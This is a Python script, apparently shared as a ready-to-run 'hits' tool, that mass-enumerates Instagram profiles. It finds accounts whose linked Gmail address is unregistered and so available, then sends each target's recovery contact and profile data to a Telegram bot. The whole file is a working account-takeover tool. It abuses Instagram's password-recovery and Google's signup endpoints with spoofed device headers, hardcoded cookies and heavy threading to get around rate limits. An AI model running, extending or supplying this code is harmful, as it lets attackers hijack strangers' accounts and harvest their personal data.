#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
MARVEL - DOOMSDAY EDITION
Owner : @SATTU_ERAA
"""

import base64
import importlib
import json
import os
import queue
import random
import re
import secrets
import subprocess
import sys
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime

for _pkg, _imp in (("requests", "requests"),):
    try:
        importlib.import_module(_imp)
    except ImportError:
        try:
            subprocess.check_call(
                [sys.executable, "-m", "pip", "install", "--quiet", _pkg],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
            importlib.invalidate_caches()
        except Exception:
            pass

import requests
from requests.adapters import HTTPAdapter

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    sys.stderr.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

# ---------- CONFIGURATION ----------
EDITION_NAME = "MARVEL - DOOMSDAY"
OWNER_HANDLE = "@SATTU_ERAA"
HITS_FILE = "marvel_doomsday_hits.txt"

MIN_FOLLOWERS = 1
MIN_USERNAME_LEN = 10
SKIP_BIO_KEYWORDS = ["threads"]
SKIP_UNDERSCORE = True

FETCH_WORKERS = 140
CHECK_WORKERS = 70
NOTIFY_WORKERS = 16

# ---------- WORKING DOC_IDS ----------
DOC_IDS = [
    "29609640381972919",
    "28036671149327607",
    "26672929172408668",
]

# ---------- REAL ID RANGES (2016 - 2024) ----------
ID_RANGES = [
    (1500000000, 3000000000),
    (3000000000, 6000000000),
    (6000000000, 11000000000),
    (11000000000, 20000000000),
    (20000000000, 43464475395),
    (43464475395, 50289297647),
    (50289297647, 57464707082),
    (57464707082, 64000000000),
    (64000000000, 75000000000),
]

# ---------- ROTATING USER AGENTS ----------
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; SM-S921B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.6478.122 Mobile Safari/537.36",
]


def random_ua():
    return random.choice(USER_AGENTS)


# ---------- DOOM EMERALD • STARK GOLD • PURE WHITE THEME ----------
EMERALD = "\x1b[38;5;36m"
BRIGHT_EM = "\x1b[38;5;48m"
GOLD = "\x1b[38;5;220m"
WHITE = "\x1b[1;37m"
DIM = "\x1b[38;5;245m"
DARK_BG = "\x1b[48;5;23m"
GOLD_BADGE = "\x1b[48;5;220m\x1b[38;5;16m\x1b[1m"
EM_BADGE = "\x1b[48;5;35m\x1b[1;37m"
BOLD = "\033[1m"
RESET = "\033[0m"
HIDE_CUR = "\033[?25l"
SHOW_CUR = "\033[?25h"

BOX_W = 54
GLYPHS = ["◈", "✦", "❖", "✪", "✧"]


def make_pool(size=32):
    s = requests.Session()
    ad = HTTPAdapter(pool_connections=size, pool_maxsize=size * 2, max_retries=0, pool_block=False)
    s.mount("https://", ad)
    s.mount("http://", ad)
    s.headers.update({"Connection": "keep-alive"})
    return s


session = make_pool(64)
_session = make_pool(48)
_notify_session = make_pool(24)

# ---------- GLOBALS & SYNCHRONIZATION ----------
hits = 0
good = 0
taken = 0
bad = 0
limit = 0
active_email = "READY"
start_time = time.time()
stop_event = threading.Event()

_stats_lock = threading.Lock()
_print_lock = threading.Lock()
_file_lock = threading.Lock()
_seen_lock = threading.Lock()
_info_lock = threading.Lock()
_tl_lock = threading.Lock()
_tok_lock = threading.Lock()

info = {}
_seen_ids = set()
_seen_emails = set()
_cached_tl = None
_cached_tokens = None
_last_status_ts = 0.0

_check_queue = queue.Queue(maxsize=4000)
_notify_queue = queue.Queue(maxsize=2000)

FALLBACK_CSRF = "sq5XaD6RSA9C59VYGx7VnAhvCoEx6rPz"
FALLBACK_LSD = "_buLoxfOOT3eDBXjGXlmn9"


def clear_screen():
    os.system("cls" if os.name == "nt" else "clear")


def render_box_header():
    g = GLYPHS[int(time.time() * 5) % len(GLYPHS)]
    return "\n".join([
        f"{DARK_BG}{BOLD}{EMERALD}╔{'═' * BOX_W}╗{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}║ {GOLD}{g} {GOLD_BADGE} {EDITION_NAME} {RESET}{DARK_BG} {GOLD}{g}{' ' * max(0, BOX_W - len(EDITION_NAME) - 9)}{BOLD}{EMERALD}║{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}║ {WHITE}{f'OWNER {OWNER_HANDLE}'.center(BOX_W - 2)} {EMERALD}║{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}╠{'═' * BOX_W}╣{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}║ {BRIGHT_EM}{f'FETCH {FETCH_WORKERS}  •  CHECK {CHECK_WORKERS}  •  ULTRA FAST'.center(BOX_W - 2)} {EMERALD}║{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}╚{'═' * BOX_W}╝{RESET}",
    ])


def format_uptime():
    sec = int(time.time() - start_time)
    h, rem = divmod(sec, 3600)
    m, s = divmod(rem, 60)
    return f"{h:02d}:{m:02d}:{s:02d}"


def build_check_box(h, g, b, mail, up, glyph):
    inner = BOX_W - 2
    summary = f"HITS: {h}  |  GOOD: {g}  |  BAD: {b}  |  {up}"
    mail_line = f"{glyph} CHECKING : {mail[:34]}"
    return "\n".join([
        f"{DARK_BG}{BOLD}{EMERALD}╔{'═' * BOX_W}╗{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}║ {GOLD}{summary.center(inner)} {EMERALD}║{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}╠{'═' * BOX_W}╣{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}║ {WHITE}{mail_line.ljust(inner)} {EMERALD}║{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}╚{'═' * BOX_W}╝{RESET}",
    ])


def display(force=False):
    global _last_status_ts
    now = time.time()
    with _stats_lock:
        h, g, b, mail = hits, good, bad, active_email
    with _print_lock:
        if not force and (now - _last_status_ts) < 0.08:
            return
        _last_status_ts = now
        glyph = GLYPHS[int(now * 6) % len(GLYPHS)]
        up = format_uptime()
        box = build_check_box(h, g, b, mail, up, glyph)
        sys.stdout.write(f"\033[5A\r{box}\n")
        sys.stdout.flush()


def prompt_credentials():
    clear_screen()
    print(render_box_header())
    print()
    print(f"{EMERALD}{BOLD}┏━ {GOLD_BADGE} TELEGRAM SETUP {RESET}")
    cid = input(f"{EMERALD}{BOLD}┃ {GOLD}◈ {WHITE}CHAT ID   {EMERALD}➤ {WHITE}").strip()
    print(RESET, end="")
    tok = input(f"{EMERALD}{BOLD}┃ {GOLD}◈ {WHITE}BOT TOKEN {EMERALD}➤ {WHITE}").strip()
    print(RESET, end="")
    print(f"{EMERALD}{BOLD}┗{'━' * BOX_W}{RESET}\n")
    if not cid or not tok:
        print(f"{EMERALD}{BOLD}[!] {WHITE}CHAT ID AND BOT TOKEN ARE REQUIRED{RESET}")
        sys.exit(1)
    return cid, tok


chat_id, token = prompt_credentials()
clear_screen()
print(render_box_header())
print()
print("\n" * 5)
display(force=True)


def mark_seen_id(uid):
    k = str(uid)
    with _seen_lock:
        if k in _seen_ids:
            return True
        if len(_seen_ids) > 400000:
            _seen_ids.clear()
        _seen_ids.add(k)
        return False


def mark_seen_email(mail):
    k = mail.strip().lower()
    with _seen_lock:
        if k in _seen_emails:
            return True
        if len(_seen_emails) > 400000:
            _seen_emails.clear()
        _seen_emails.add(k)
        return False


# ---------- GOOGLE TL TOKEN ----------
def _set_tl(tl):
    global _cached_tl
    tl = (tl or "").strip()
    if not tl:
        return
    with _tl_lock:
        _cached_tl = tl
        try:
            with open("google.txt", "w", encoding="utf-8") as w:
                w.write(tl)
        except Exception:
            pass


def _get_tl():
    global _cached_tl
    with _tl_lock:
        if _cached_tl:
            return _cached_tl
        try:
            if os.path.exists("google.txt"):
                with open("google.txt", "r", encoding="utf-8") as ys:
                    val = ys.read().strip()
                    if val:
                        _cached_tl = val
                        return val
        except Exception:
            pass
    return None


def zenkai_google_token():
    while not stop_event.is_set():
        try:
            url = "https://accounts.google.com/_/signup/validatepersonaldetails"
            params = {"hl": "en-GB", "_reqid": "46000", "rt": "j"}
            payload = {
                "continue": "https://accounts.google.com/ManageAccount?nc=1",
                "f.req": '["AEThLlw3_SjR2r7ZvRrESUg3K4e9eBWmlOC4rULBmw9UAcZVy1db7ezAlKKPXcOeac71VE9Ducrl",null,null,null,null,0,0,"aesowns","aesowns",null,0,null,1,[],1]',
                "azt": "AFoagUUWePV-jOFGpL5c7eI9kfCfGnCl5w:1776669382039",
                "cookiesDisabled": "false",
                "deviceinfo": '[null,null,null,null,null,"IN",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,1,null,0,1,"",null,null,2,2,2]',
                "gmscoreversion": "null",
                "flowName": "GlifWebSignIn",
                "checkConnection": "youtube:301",
                "checkedDomains": "youtube",
                "pstMsg": "1",
                "": "",
            }
            headers = {
                "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
                "sec-ch-ua": '"Chromium";v="139", "Not;A=Brand";v="99"',
                "x-same-domain": "1",
                "google-accounts-xsrf": "1",
                "sec-ch-ua-mobile": "?1",
                "sec-ch-ua-platform": '"Android"',
                "x-chrome-connected": "source=Chrome,eligible_for_consistency=true",
                "origin": "https://accounts.google.com",
                "x-client-data": "CP/xygE=",
                "sec-fetch-site": "same-origin",
                "sec-fetch-mode": "cors",
                "sec-fetch-dest": "empty",
                "referer": "https://accounts.google.com/createaccount?flowName=GlifWebSignIn&flowEntry=ServiceLogin",
                "accept-language": "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
                "Cookie": "__Host-GAPS=1:6oR-TWX06t3JKSEu3DqYRT_IWnQLlw:Rc9Z7lHTPNW6qMCN",
            }
            response = _session.post(url, params=params, data=payload, headers=headers, timeout=10)
            response.encoding = "utf-8"
            text = response.text
            if text.startswith(")]}'"):
                text = text[4:]
            data = json.loads(text)
            tl_1 = data[0][1][2]

            url = "https://accounts.google.com/_/signup/validatebasicinfo"
            params = {"hl": "en-GB", "TL": tl_1, "_reqid": "346000", "rt": "j"}
            payload["f.req"] = '["TL:' + tl_1 + '",2015,4,15,2,null,null,0,null,null,0,0]'
            headers["referer"] = (
                "https://accounts.google.com/signup/v2/birthdaygender?flowName=GlifWebSignIn&flowEntry=ServiceLogin&TL="
                + tl_1
            )
            response = _session.post(url, params=params, data=payload, headers=headers, timeout=10)
            response.encoding = "utf-8"
            text = response.text
            if text.startswith(")]}'"):
                text = text[4:]
            data = json.loads(text)
            tl = data[0][0][4].split("TL:")[1]
            _set_tl(tl)
        except Exception:
            pass
        time.sleep(2.5)


# ---------- RESET PASSWORD & MASKED RECOVERY ----------
def reset_password(username):
    try:
        url = "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/"
        headers = {
            "User-Agent": "Instagram 370.1.0.43.96 Android",
            "x-csrftoken": "missing",
            "accept-language": "en-IN, en-US",
            "Content-Type": "application/x-www-form-urlencoded",
            "x-ig-app-id": "936619743392459",
            "x-requested-with": "XMLHttpRequest",
            "origin": "https://www.instagram.com",
            "referer": "https://www.instagram.com/accounts/password/reset/",
        }
        data = {"email_or_username": username, "flow": "fxcal"}
        response = session.post(url, data=data, headers=headers, timeout=8)
        response.encoding = "utf-8"
        result = response.json()
        if result.get("status") == "ok":
            return result.get("obfuscated_email") or result.get("contact_point")
        return None
    except Exception:
        return None


def get_masked(query):
    if not query:
        return None
    if SKIP_UNDERSCORE and "_" in query:
        return None
    try:
        s = requests.Session()
        s.get("https://www.instagram.com/accounts/password/reset/", timeout=8)
        csrf = s.cookies.get("csrftoken", "")
        headers = {
            "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36",
            "X-CSRFToken": csrf,
            "X-IG-App-ID": "936619743392459",
            "X-Requested-With": "XMLHttpRequest",
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": "https://www.instagram.com",
            "Referer": "https://www.instagram.com/accounts/password/reset/",
        }
        resp = s.post(
            "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/",
            data={"email_or_username": query},
            headers=headers,
            timeout=8,
        )
        result = resp.json()
        if result.get("status") == "ok":
            return result.get("obfuscated_email") or result.get("contact_point")
    except Exception:
        pass
    return None


# ---------- GMAIL CHECK ----------
def check_gmail(target_email):
    global hits, taken
    usr = target_email.split("@")[0]

    if SKIP_UNDERSCORE and ("_" in usr or "_" in target_email):
        return

    masked = reset_password(usr)
    if masked:
        with _stats_lock:
            hits += 1
        display(force=True)
        enqueue_hit(masked, usr, target_email)
        return

    tl = _get_tl()
    if not tl:
        time.sleep(0.4)
        tl = _get_tl()
        if not tl:
            return

    url = "https://accounts.google.com/_/signup/usernameavailability"
    params = {"hl": "en-GB", "TL": tl, "_reqid": "446000", "rt": "j"}
    payload = {
        "continue": "https://accounts.google.com/ManageAccount?nc=1",
        "f.req": '["TL:' + tl + '","' + usr + '",0,0,1,null,1,2464]',
        "azt": "AFoagUUWePV-jOFGpL5c7eI9kfCfGnCl5w:1776669382039",
        "cookiesDisabled": "false",
        "deviceinfo": '[null,null,null,null,null,"IN",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,1,null,0,1,"",null,null,2,2,2]',
        "gmscoreversion": "null",
        "flowName": "GlifWebSignIn",
        "checkConnection": "youtube:301",
        "checkedDomains": "youtube",
        "pstMsg": "1",
        "": "",
    }
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
        "sec-ch-ua": '"Chromium";v="139", "Not;A=Brand";v="99"',
        "x-same-domain": "1",
        "google-accounts-xsrf": "1",
        "sec-ch-ua-mobile": "?1",
        "sec-ch-ua-platform": '"Android"',
        "x-chrome-connected": "source=Chrome,eligible_for_consistency=true",
        "origin": "https://accounts.google.com",
        "x-client-data": "CP/xygE=",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://accounts.google.com/signup/v2/createusername?flowName=GlifWebSignIn&flowEntry=ServiceLogin&TL=" + tl,
        "accept-language": "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
        "Cookie": "__Host-GAPS=1:6oR-TWX06t3JKSEu3DqYRT_IWnQLlw:Rc9Z7lHTPNW6qMCN",
    }
    try:
        response = _session.post(url, params=params, data=payload, headers=headers, timeout=8)
        response.encoding = "utf-8"
        if '"gf.uar",1' in response.text:
            with _stats_lock:
                hits += 1
            display(force=True)
            gmail = get_masked(usr)
            enqueue_hit(gmail, usr, target_email)
        else:
            with _stats_lock:
                taken += 1
            display()
    except Exception:
        with _stats_lock:
            taken += 1
        display()


# ---------- INSTAGRAM EMAIL CHECK ----------
def lookup(target_email):
    global bad, good, limit
    if not target_email:
        return
    if SKIP_UNDERSCORE and "_" in target_email:
        return

    url = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
    device = str(uuid.uuid4())
    family = str(uuid.uuid4())
    android = "android-" + secrets.token_hex(8)

    bloks_versioning_id = "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
    bloks_version = "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"

    payload = {
        "params": '{"client_input_params":{"aac":"{\\"aac_init_timestamp\\":'
        + str(int(time.time()))
        + ',\\"aacjid\\":\\"'
        + str(uuid.uuid4())
        + '\\",\\"aaccs\\":\\"'
        + secrets.token_urlsafe(32)
        + '\\"}","flash_call_permissions_status":{"READ_PHONE_STATE":"PERMANENTLY_DENIED","READ_CALL_LOG":"DENIED","ANSWER_PHONE_CALLS":"DENIED"},"was_headers_prefill_available":0,"network_bssid":null,"sfdid":"","fetched_email_token_list":{},"search_query":"'
        + target_email
        + '","auth_secure_device_id":"","ig_oauth_token":[],"cloud_trust_token":null,"was_headers_prefill_used":0,"sso_accounts_auth_data":[],"encrypted_msisdn":"","device_network_info":null,"text_input_id":"akyuf0:61","zero_balance_state":null,"android_build_type":"release","accounts_list":[],"is_oauth_without_permission":0,"ig_android_qe_device_id":"'
        + device
        + '","gms_incoming_call_retriever_eligibility":"client_not_supported","search_screen_type":"email_or_username","is_whatsapp_installed":1,"lois_settings":{"lois_token":""},"ig_vetted_device_nonce":null,"headers_infra_flow_id":"","fetched_email_list":[]},"server_params":{"event_request_id":"'
        + str(uuid.uuid4())
        + '","is_from_logged_out":0,"layered_homepage_experiment_group":null,"device_id":"'
        + android
        + '","login_surface":"login_home","waterfall_id":"'
        + str(uuid.uuid4())
        + '","INTERNAL__latency_qpl_instance_id":6.3987980400102E13,"is_platform_login":0,"context_data":"","login_entry_point":"logged_out","INTERNAL__latency_qpl_marker_id":36707139,"family_device_id":"'
        + family
        + '","offline_experiment_group":"caa_iteration_v3_perf_ig_4","access_flow_version":"pre_mt_behavior","is_from_logged_in_switcher":0,"qe_device_id":"'
        + device
        + '"}}',
        "bk_client_context": '{"bloks_version":"' + bloks_version + '","styles_id":"instagram"}',
        "bloks_versioning_id": bloks_versioning_id,
    }
    headers = {
        "User-Agent": "Instagram 370.1.0.43.96 Android (34/14; 450dpi; 1080x2207; samsung; SM-A235F; a23; qcom; en_IN; 704872281)",
        "accept-language": "en-IN, en-US",
        "x-bloks-version-id": bloks_versioning_id,
        "x-fb-friendly-name": "IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/",
        "x-ig-android-id": android,
        "x-ig-app-id": "567067343352427",
        "x-ig-app-locale": "en_IN",
        "x-ig-client-endpoint": "com.bloks.www.caa.ar.search",
        "x-ig-device-id": device,
        "x-ig-family-device-id": family,
        "x-ig-timezone-offset": str(datetime.now().astimezone().utcoffset().total_seconds()),
        "x-mid": base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip("="),
        "x-pigeon-rawclienttime": str(time.time()),
        "x-pigeon-session-id": f"UFS-{uuid.uuid4()}-0",
    }
    try:
        response = session.post(url, data=payload, headers=headers, timeout=8)
        response.encoding = "utf-8"
        if target_email in response.text:
            with _stats_lock:
                good += 1
            display()
            check_gmail(target_email)
        elif "Sorry, something" in response.text:
            with _stats_lock:
                limit += 1
            display()
        else:
            with _stats_lock:
                bad += 1
            display()
    except Exception:
        with _stats_lock:
            bad += 1
        display()


# ---------- HIT FORMAT & DELIVERY ----------
def enqueue_hit(gmail, usr, target_email):
    try:
        _notify_queue.put_nowait((gmail, usr, target_email))
    except queue.Full:
        pass


def zenkai_bot_send(bot_tok, cid, gmail, usr, target_email):
    username = usr
    with _info_lock:
        data = dict(info.get(username, {}))

    followers = data.get("follower_count", "N/A")
    following = data.get("following_count", "N/A")
    posts = data.get("media_count", 0) or 0
    full_name = data.get("full_name", "N/A")
    biography = (data.get("biography") or "N/A")[:60]
    is_private = data.get("is_private", "N/A")
    is_business = data.get("is_business", "N/A")

    meta_status = "Meta" if posts > 20 else "Fresh"
    restore_email = gmail if gmail else "Not Found"

    msg = f"""
<b>{EDITION_NAME} — HIT</b>
━━━━━━━━━━━━━━━━━━━━━━━━━

<b>Username</b>  →  <code>@{username}</code>
<b>Name</b>      →  {full_name}
<b>Email</b>     →  <code>{target_email}</code>
<b>Recovery</b>  →  <code>{restore_email}</code>

━━━━━━━━━━━━━━━━━━━━━━━━━

<b>Followers</b>  →  {followers}
<b>Following</b>  →  {following}
<b>Posts</b>      →  {posts}
<b>Private</b>    →  {is_private}
<b>Business</b>   →  {is_business}
<b>Bio</b>        →  {biography}
<b>Status</b>     →  {meta_status}

━━━━━━━━━━━━━━━━━━━━━━━━━

<b>Owner</b> : {OWNER_HANDLE}

<b>Link</b> → <a href="https://instagram.com/{username}">instagram.com/{username}</a>
    """.strip()

    console_hit = "\n".join([
        "",
        f"{DARK_BG}{BOLD}{EMERALD}╔{'═' * BOX_W}╗{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}║ {GOLD_BADGE} {EDITION_NAME} HIT {RESET}{DARK_BG}{' ' * max(0, BOX_W - len(EDITION_NAME) - 7)}{BOLD}{EMERALD}║{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}╠{'═' * BOX_W}╣{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}║ {GOLD}USER     {EMERALD}➤ {WHITE}{f'@{username}'[:40].ljust(40)} {EMERALD}║{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}║ {GOLD}EMAIL    {EMERALD}➤ {WHITE}{target_email[:40].ljust(40)} {EMERALD}║{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}║ {GOLD}RECOVERY {EMERALD}➤ {WHITE}{str(restore_email)[:40].ljust(40)} {EMERALD}║{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}║ {GOLD}STATS    {EMERALD}➤ {WHITE}{f'{followers}F / {posts}P / {meta_status}'[:40].ljust(40)} {EMERALD}║{RESET}",
        f"{DARK_BG}{BOLD}{EMERALD}╚{'═' * BOX_W}╝{RESET}",
    ])

    with _print_lock:
        sys.stdout.write("\r" + " " * 95 + "\r")
        print(console_hit)
        print("\n" * 5)
    display(force=True)

    plain = re.sub(r"<[^>]+>", "", msg)
    with _file_lock:
        try:
            with open(HITS_FILE, "a", encoding="utf-8") as f:
                f.write(plain + "\n" + ("═" * 44) + "\n")
        except Exception:
            pass

    try:
        _notify_session.post(
            f"https://api.telegram.org/bot{bot_tok}/sendMessage",
            json={"chat_id": cid, "text": msg, "parse_mode": "HTML", "disable_web_page_preview": True},
            timeout=10,
        )
    except Exception:
        pass


# ---------- TOKEN EXTRACTION ----------
def _set_tokens(csrf, lsd):
    global _cached_tokens
    with _tok_lock:
        _cached_tokens = (csrf, lsd)
        try:
            with open("tokens.txt", "w", encoding="utf-8") as fd:
                fd.write(f"{csrf}|{lsd}")
        except Exception:
            pass


def get_tokens():
    while not stop_event.is_set():
        try:
            headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "x-ig-app-id": "936619743392459",
                "origin": "https://www.instagram.com",
                "referer": "https://www.instagram.com/",
            }
            response = session.get("https://www.instagram.com/", headers=headers, timeout=10)
            response.encoding = "utf-8"
            csrf = response.cookies.get("csrftoken", "")
            html = response.text
            lsd = None
            m = re.search(r'"LSD",\[\],{"token":"([^"]+)"', html)
            if m:
                lsd = m.group(1)
            else:
                shared = re.search(r"window\._sharedData\s*=\s*({.*?});", html, re.DOTALL)
                if shared:
                    try:
                        data = json.loads(shared.group(1))
                        lsd = data.get("config", {}).get("csrf_token")
                    except Exception:
                        pass
            if csrf and lsd:
                _set_tokens(csrf, lsd)
        except Exception:
            pass
        time.sleep(1.5)


def load_tokens():
    with _tok_lock:
        if _cached_tokens:
            return _cached_tokens
        try:
            if os.path.exists("tokens.txt"):
                with open("tokens.txt", "r", encoding="utf-8") as file:
                    parts = file.read().strip().split("|")
                    if len(parts) == 2 and parts[0] and parts[1]:
                        return parts[0], parts[1]
        except Exception:
            pass
    return FALLBACK_CSRF, FALLBACK_LSD


# ---------- FAST PIPELINE WORKERS ----------
def get_usernames():
    global active_email
    cookies = {
        "rur": "PRN%2C17841437401570337%2C1796697361%3A01ff3ae6d38b6afe5f333b3e6fe36589d24440519fece09a1b5d624c9b7007f229d20c42"
    }
    while not stop_event.is_set():
        try:
            csrf, lsd = load_tokens()
            headers = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
                "Content-Type": "application/x-www-form-urlencoded",
                "x-bloks-version-id": "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
                "x-ig-app-id": "936619743392459",
                "x-fb-lsd": lsd,
                "sec-ch-prefers-color-scheme": "dark",
                "x-csrftoken": csrf,
                "sec-ch-ua": '"Not-A.Brand";v="99", "Google Chrome";v="157", "Chromium";v="157"',
                "sec-ch-ua-mobile": "?0",
                "sec-ch-ua-platform": '"Windows"',
                "origin": "https://www.instagram.com",
                "sec-fetch-site": "same-origin",
            }

            id_range = random.choice(ID_RANGES)
            user_id = random.randint(id_range[0], id_range[1])
            if mark_seen_id(user_id):
                continue

            payload = {
                "lsd": lsd,
                "fb_api_caller_class": "RelayModern",
                "fb_api_req_friendly_name": "PolarisProfilePageContentQuery",
                "variables": '{"enable_integrity_filters":true,"id":"'
                + str(user_id)
                + '","__relay_internal__pv__PolarisCannesGuardianExperienceEnabledrelayprovider":true,"__relay_internal__pv__PolarisCASB976ProfileEnabledrelayprovider":false,"__relay_internal__pv__PolarisProfileInformTreatmentBannerEnabledrelayprovider":false,"__relay_internal__pv__PolarisWebSchoolsEnabledrelayprovider":false,"__relay_internal__pv__PolarisProfileRingsGradientEnabledrelayprovider":true,"__relay_internal__pv__PolarisDSA16EntrypointEnabledrelayprovider":false,"__relay_internal__pv__PolarisRepostsConsumptionEnabledrelayprovider":true,"__relay_internal__pv__PolarisShortDramaEnabledrelayprovider":true}',
                "server_timestamps": "true",
                "doc_id": random.choice(DOC_IDS),
            }
            response = session.post(
                "https://www.instagram.com/api/graphql",
                headers=headers,
                data=payload,
                cookies=cookies,
                timeout=8,
            )
            response.encoding = "utf-8"
            text = response.text
            if text.startswith("for"):
                text = text[9:]
            resp_json = json.loads(text)
            user = resp_json.get("data", {}).get("user") or {}
            username = (user.get("username") or "").strip()
            followers = user.get("follower_count", 0)
            pk_id = user.get("pk")
            biography = user.get("biography") or ""

            if username and pk_id and followers and followers >= MIN_FOLLOWERS:
                if SKIP_UNDERSCORE and "_" in username:
                    continue
                if len(username) < MIN_USERNAME_LEN:
                    continue
                if any(kw in biography.lower() for kw in SKIP_BIO_KEYWORDS):
                    continue

                target_email = username + "@gmail.com"
                if mark_seen_email(target_email):
                    continue

                with _info_lock:
                    if len(info) > 150000:
                        info.clear()
                    info[username] = user

                with _stats_lock:
                    active_email = target_email
                display()

                try:
                    _check_queue.put_nowait(target_email)
                except queue.Full:
                    lookup(target_email)
        except Exception:
            pass


def _lookup_worker():
    while not stop_event.is_set():
        try:
            target_email = _check_queue.get(timeout=0.4)
        except queue.Empty:
            continue
        try:
            lookup(target_email)
        finally:
            _check_queue.task_done()


def _notify_worker():
    while not stop_event.is_set() or not _notify_queue.empty():
        try:
            gmail, usr, target_email = _notify_queue.get(timeout=0.5)
        except queue.Empty:
            continue
        try:
            zenkai_bot_send(token, chat_id, gmail, usr, target_email)
        finally:
            _notify_queue.task_done()


def _ui_pulse():
    while not stop_event.is_set():
        display(force=True)
        time.sleep(0.25)


# ---------- MAIN ----------
if __name__ == "__main__":
    sys.stdout.write(HIDE_CUR)
    threading.Thread(target=zenkai_google_token, daemon=True).start()
    threading.Thread(target=get_tokens, daemon=True).start()
    threading.Thread(target=_ui_pulse, daemon=True).start()

    for _ in range(NOTIFY_WORKERS):
        threading.Thread(target=_notify_worker, daemon=True).start()

    with ThreadPoolExecutor(max_workers=FETCH_WORKERS + CHECK_WORKERS) as executor:
        for _ in range(FETCH_WORKERS):
            executor.submit(get_usernames)
        for _ in range(CHECK_WORKERS):
            executor.submit(_lookup_worker)
        try:
            while not stop_event.is_set():
                time.sleep(1)
        except KeyboardInterrupt:
            stop_event.set()
            sys.stdout.write(SHOW_CUR)
            print(f"\n{DARK_BG}{BOLD}{EMERALD} {GOLD_BADGE} {EDITION_NAME} STOPPED • {OWNER_HANDLE} {RESET}")